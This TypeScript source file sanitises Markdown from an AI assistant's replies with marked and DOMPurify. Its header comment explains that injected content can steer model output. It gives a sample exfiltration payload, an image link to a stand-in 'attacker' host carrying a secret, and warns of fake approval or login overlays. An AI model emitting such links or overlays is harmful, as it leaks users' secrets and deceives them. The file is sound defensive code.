import { API_PREFIX } from '@opentruffle/shared';
import DOMPurify, { type DOMPurify as Purifier } from 'dompurify';
import { Marked, type Tokens } from 'marked';

/**
 * Markdown for assistant messages. Model output is untrusted (§9: it can be steered by ingested
 * content), so it is rendered with marked and sanitised with DOMPurify before it reaches the DOM:
 *
 * - Nothing loads without a click. Images are shown only from the box's own attachment store;
 *   a remote image becomes a plain link, so `![](https://attacker/?d=<secret>)` cannot
 *   exfiltrate anything just by being rendered (and the browser is not behind the box's
 *   air-gap firewall).
 * - No styling hooks. `class` survives only as `language-*` on `<code>`, `style`/`id`/`data-*`
 *   never do, so a reply cannot reuse the app's own utility classes to draw a fake approval or
 *   login screen over the UI.
 * - `<input>` is only ever a disabled checkbox (GFM task lists).
 */

const ATTACHMENT_PREFIX = `${API_PREFIX}/attachments/`;
/** The box's noVNC sign-in page (A16): the browser tools hand the model a relative link to it. */
const BROWSER_SIGN_IN = `${API_PREFIX}/browser/vnc`;

/**
 * Link targets that survive sanitising: http(s), mailto, one attachment (or its thumbnail),
 * in-page anchors and the box's own browser sign-in page (`/api/browser/vnc?profile=…`, same
 * origin). The attachment form is exact, so `/api/attachments/../…` cannot reach another route.
 */
export const ALLOWED_URI =
  /^(?:https?:|mailto:|\/api\/attachments\/[A-Za-z0-9_-]+(?:\/thumb)?(?:[?#]|$)|\/api\/browser\/vnc(?:\?|$)|#)/i;

/** Whether a relative href is the browser sign-in page (opened in a new tab). */
export function isBrowserSignInHref(href: string): boolean {
  return href === BROWSER_SIGN_IN || href.startsWith(`${BROWSER_SIGN_IN}?`);
}

const BARE_SIGN_IN = /(^|[\s(:])(\/api\/browser\/vnc\?[^\s)<>"'`\]]+)/g;

function replaceBareSignIn(segment: string): string {
  return segment.replace(BARE_SIGN_IN, (m, pre: string, path: string, offset: number, whole: string) => {
    // `](/api/…)` is already a link target; `(/api/…)` without `]` is prose in parentheses.
    if (pre === '(' && whole[offset - 1] === ']') return m;
    if (pre === ':' && /https?$/i.test(whole.slice(Math.max(0, offset - 5), offset))) return m;
    const trimmed = path.replace(/[.,;!?]+$/, '');
    return `${pre}[Open the sign-in page](${trimmed})${path.slice(trimmed.length)}`;
  });
}

/** Replace bare sign-in paths in plain prose while leaving CommonMark inline `` `...` `` code spans untouched. */
function linkOutsideInlineCode(part: string): string {
  if (!part.includes('`')) return replaceBareSignIn(part);
  let out = '';
  let plainStart = 0;
  let i = 0;
  while (i < part.length) {
    if (part[i] !== '`') {
      i += 1;
      continue;
    }
    let ticks = 1;
    while (i + ticks < part.length && part[i + ticks] === '`') ticks += 1;
    // Find the next run of *exactly* `ticks` backticks (CommonMark §6.1).
    let close = -1;
    let j = i + ticks;
    while (j < part.length) {
      if (part[j] !== '`') {
        j += 1;
        continue;
      }
      let run = 1;
      while (j + run < part.length && part[j + run] === '`') run += 1;
      if (run === ticks) {
        close = j;
        break;
      }
      j += run;
    }
    if (close === -1) {
      // Unmatched backtick run: treat as literal prose.
      i += ticks;
      continue;
    }
    out += replaceBareSignIn(part.slice(plainStart, i));
    out += part.slice(i, close + ticks);
    i = close + ticks;
    plainStart = i;
  }
  out += replaceBareSignIn(part.slice(plainStart));
  return out;
}

/**
 * A bare sign-in path in a reply (`… sign in here: /api/browser/vnc?profile=amc`) becomes a
 * Markdown link, since Markdown only autolinks absolute URLs. Paths already inside a link, inline
 * code or a fenced code block are left alone.
 */
export function linkBrowserSignIn(src: string): string {
  if (!src.includes(BROWSER_SIGN_IN)) return src;
  return src
    .split(/(^ {0,3}(?:```|~~~)[\s\S]*?(?:^ {0,3}(?:```|~~~)|(?![\s\S])))/m)
    .map((part, i) => (i % 2 === 1 ? part : linkOutsideInlineCode(part)))
    .join('');
}

/** Whether a relative href is a file in the attachment store (opened in a new tab). */
export function isAttachmentHref(href: string): boolean {
  return href.startsWith(ATTACHMENT_PREFIX) && ALLOWED_URI.test(href);
}

/** Image sources that may load automatically: same-origin attachment URLs only. */
export function isLocalImageSrc(src: string): boolean {
  if (!src.startsWith(ATTACHMENT_PREFIX)) return false;
  const rest = src.slice(ATTACHMENT_PREFIX.length);
  return /^[A-Za-z0-9_-]+(?:\/thumb)?$/.test(rest);
}

/** The only `class` values kept: a fenced code block's language. */
export function isAllowedClass(tagName: string, value: string): boolean {
  return tagName.toUpperCase() === 'CODE' && /^language-[\w+#-]{1,40}$/.test(value.trim());
}

/**
 * Plain-value attributes Markdown itself produces: a list's first number and a table cell's
 * alignment. The sanitiser checks every attribute value against ALLOWED_URI, which no number or
 * keyword passes, so these are kept by an exact match instead (without them "3." renders as "1."
 * and a column of amounts loses its right alignment).
 */
export function isAllowedPlainAttr(tagName: string, name: string, value: string): boolean {
  const tag = tagName.toUpperCase();
  if (name === 'start') return tag === 'OL' && /^\d{1,9}$/.test(value);
  if (name === 'align') return (tag === 'TH' || tag === 'TD') && /^(?:left|center|right)$/.test(value);
  return false;
}

/** Outbound links built from model or connector data (link previews, citations): http(s) only. */
export function isHttpUrl(href: string): boolean {
  const s = href.trim();
  if (!/^https?:\/\//i.test(s) || /\s/.test(s)) return false;
  try {
    const u = new URL(s);
    return (u.protocol === 'https:' || u.protocol === 'http:') && u.hostname.length > 0;
  } catch {
    return false;
  }
}

const escapeHtml = (s: string) =>
  s.replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;').replace(/"/g, '&quot;').replace(/'/g, '&#39;');

function hostOf(href: string): string | null {
  try {
    return new URL(href).hostname.replace(/^www\./, '');
  } catch {
    return null;
  }
}

/** `![alt](src)`: local attachments render inline; anything else becomes a link to click. */
export function renderImageToken({ href, title, text }: Pick<Tokens.Image, 'href' | 'title' | 'text'>): string {
  const alt = text.trim();
  const titleAttr = title ? ` title="${escapeHtml(title)}"` : '';
  if (isLocalImageSrc(href)) {
    return `<img src="${escapeHtml(href)}" alt="${escapeHtml(alt)}"${titleAttr}>`;
  }
  if (/^https?:/i.test(href)) {
    const host = hostOf(href);
    const label = alt ? `Image: ${alt}` : host ? `Image from ${host}` : 'Image';
    return `<a href="${escapeHtml(href)}" title="${escapeHtml(title || 'Remote image, not loaded automatically')}">${escapeHtml(label)}</a>`;
  }
  return alt ? escapeHtml(alt) : '';
}

const marked = new Marked({
  gfm: true,
  breaks: true,
  async: false,
  renderer: {
    image(token: Tokens.Image) {
      return renderImageToken(token);
    },
  },
});

const PURIFY = {
  ALLOWED_TAGS: [
    'p',
    'br',
    'strong',
    'em',
    'del',
    's',
    'code',
    'pre',
    'blockquote',
    'ul',
    'ol',
    'li',
    'a',
    'h1',
    'h2',
    'h3',
    'h4',
    'h5',
    'h6',
    'hr',
    'table',
    'thead',
    'tbody',
    'tr',
    'th',
    'td',
    'img',
    'input',
    'span',
    'mark',
    'sup',
    'sub',
  ],
  ALLOWED_ATTR: ['href', 'title', 'src', 'alt', 'type', 'checked', 'disabled', 'align', 'start', 'class'],
  ALLOW_DATA_ATTR: false,
  ALLOW_ARIA_ATTR: false,
  ALLOWED_URI_REGEXP: ALLOWED_URI,
};

let instance: Purifier | null = null;

/** A private DOMPurify instance, so these hooks never leak into other sanitiser users. */
function purifier(): Purifier {
  if (instance) return instance;
  const p = DOMPurify(window);
  p.addHook('uponSanitizeAttribute', (node, data) => {
    const tag = node.tagName;
    if (data.attrName === 'class' && !isAllowedClass(tag, data.attrValue)) data.keepAttr = false;
    if (data.attrName === 'src' && (tag !== 'IMG' || !isLocalImageSrc(data.attrValue.trim()))) data.keepAttr = false;
    if (data.attrName === 'href' && tag !== 'A') data.keepAttr = false;
    if (isAllowedPlainAttr(tag, data.attrName, data.attrValue)) data.forceKeepAttr = true;
  });
  p.addHook('afterSanitizeAttributes', (node) => {
    if (node.tagName === 'A') {
      const href = node.getAttribute('href') ?? '';
      // Everything a link can point at leaves the app: a same-tab navigation would replace the
      // installed PWA (which has no back button) with a web page, a PDF or a download.
      if (/^(https?|mailto):/i.test(href) || isBrowserSignInHref(href) || isAttachmentHref(href)) {
        node.setAttribute('target', '_blank');
        node.setAttribute('rel', 'noopener noreferrer');
      }
    }
    if (node.tagName === 'IMG') {
      node.setAttribute('loading', 'lazy');
      node.setAttribute('decoding', 'async');
    }
    if (node.tagName === 'INPUT') {
      node.setAttribute('type', 'checkbox');
      node.setAttribute('disabled', '');
    }
  });
  instance = p;
  return p;
}

export function renderMarkdown(src: string): string {
  const html = marked.parse(linkBrowserSignIn(src)) as string;
  return purifier().sanitize(html, PURIFY) as unknown as string;
}

/**
 * Close a dangling code fence while streaming so half-written code renders as code rather than
 * flashing as prose.
 */
export function closeOpenFence(src: string): string {
  const fences = src.match(/^ {0,3}(```|~~~)/gm)?.length ?? 0;
  return fences % 2 === 1 ? `${src}\n\`\`\`` : src;
}

/** FTS snippets: only `<mark>` survives (§1.2 C13: "everything else is escaped"). */
export function sanitizeSnippet(snippet: string): string {
  return DOMPurify.sanitize(snippet, {
    ALLOWED_TAGS: ['mark'],
    ALLOWED_ATTR: [],
    ALLOW_DATA_ATTR: false,
    ALLOW_ARIA_ATTR: false,
  }) as unknown as string;
}
